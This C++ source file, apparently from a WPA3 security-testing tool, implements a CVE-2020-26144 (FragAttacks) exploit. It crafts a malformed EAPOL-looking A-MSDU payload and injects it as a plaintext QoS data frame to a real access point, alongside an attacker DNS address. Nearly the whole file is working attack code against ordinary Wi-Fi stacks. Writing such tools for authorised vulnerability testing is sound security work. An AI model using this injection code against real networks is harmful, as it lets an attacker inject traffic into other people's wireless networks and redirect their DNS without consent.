#include "attacks/mc_mitm/amsdu/amsdu_26144.h"
#include <array>
#include <string_view>
#include "attacks/mc_mitm/wifi_util.h"
#include "logger/log.h"
#include "net_parser/byte_order.h"
#include "net_parser/dot11/data.h"
#include "net_parser/eap_defs.h"
#include "net_parser/llc_snap_defs.h"

namespace wpa3_tester::amsdu {
using namespace std;
constexpr uint16_t QOS_DATA_SEQ_NUM = 0;
constexpr size_t MALFORMED_EAPOL_LEAD_SIZE = 8;
constexpr uint8_t MALFORMED_FILL_BYTE = 'X';
constexpr uint8_t MALFORMED_PAD_BYTE = 'Y';
constexpr uint16_t MALFORMED_BOGUS_LENGTH = 16;
constexpr size_t MALFORMED_BOGUS_DATA_SIZE = MALFORMED_BOGUS_LENGTH;
constexpr size_t MALFORMED_PAD_SIZE = 2;
constexpr uint8_t MALFORMED_EAPOL_LENGTH_BYTE = 0;
constexpr array MALFORMED_EAPOL_HEADER = {
	eap::EAPOL_VERSION,
	static_cast<uint8_t>(eap::EAPOL_EAP),
	MALFORMED_EAPOL_LENGTH_BYTE,
	MALFORMED_EAPOL_LENGTH_BYTE,
};
constexpr size_t MALFORMED_PREFIX_SIZE = sizeof(llc_snap::Header) + MALFORMED_EAPOL_HEADER.size() +
	MALFORMED_EAPOL_LEAD_SIZE + sizeof(uint16_t) + MALFORMED_BOGUS_DATA_SIZE + MALFORMED_PAD_SIZE;

void AmsduAttack26144::perform_attack_hook() { inject_amsdu_26144(); }

bool AmsduAttack26144::should_schedule_dns_probe() const { return true; }

void AmsduAttack26144::inject_amsdu_26144() {
	if(cve26144_injected_) { return; }
	cve26144_injected_ = true;
	log(LogLevel::INFO, "A-MSDU CVE-2020-26144: injecting plaintext EAPOL A-MSDU -> real AP (dns={})", attacker_dns_v6);
	const MacAddr ap_mac = ap.get(SK::mac);
	const MacAddr client_mac = client_state.get_mac();
	const auto payload = build_amsdu_payload();
	const auto frame = dot11::make_qos_data_frame(ap_mac,
		client_mac,
		ap_mac,
		QOS_DATA_SEQ_NUM,
		dot11::QOS_AMSDU_PRESENT,
		/*to_ds=*/true,
		/*from_ds=*/false,
		false,
		payload);
	send_to_real(ensure_radiotap(frame));
}

vector<uint8_t> AmsduAttack26144::build_amsdu_payload() const {
	// malformed EAPOL-looking A-MSDU payload (FragAttacks eapol-amsdu-bad)
	// Linux 4.9+/FreeBSD strip the first 8 bytes when they look like LLC/SNAP
	// (our first 8 bytes are AA AA 03 00 00 00 88 8E = EAPOL LLC/SNAP)
	const auto llc_eapol = llc_snap::to_bytes(llc_snap::HDR_EAPOL);
	// AP receives this frame from the client, so subframe SA must match client.
	const auto sf2 = build_ra_subframe(client_state.get_mac());
	vector<uint8_t> payload;
	payload.reserve(MALFORMED_PREFIX_SIZE + sf2.size());
	payload.insert(payload.end(), llc_eapol.begin(), llc_eapol.end());
	// EAPOL header: version=1 (multicast bit in stripped view), type=EAP, len=0
	payload.insert(payload.end(), MALFORMED_EAPOL_HEADER.begin(), MALFORMED_EAPOL_HEADER.end());
	payload.insert(payload.end(), MALFORMED_EAPOL_LEAD_SIZE, MALFORMED_FILL_BYTE);
	const auto bogus_len = byte_order::to_be(MALFORMED_BOGUS_LENGTH);
	payload.insert(payload.end(), bogus_len.begin(), bogus_len.end());
	payload.insert(payload.end(), MALFORMED_BOGUS_DATA_SIZE, MALFORMED_FILL_BYTE);
	payload.insert(payload.end(), MALFORMED_PAD_SIZE, MALFORMED_PAD_BYTE);
	payload.insert(payload.end(), sf2.begin(), sf2.end());
	return payload;
}
}
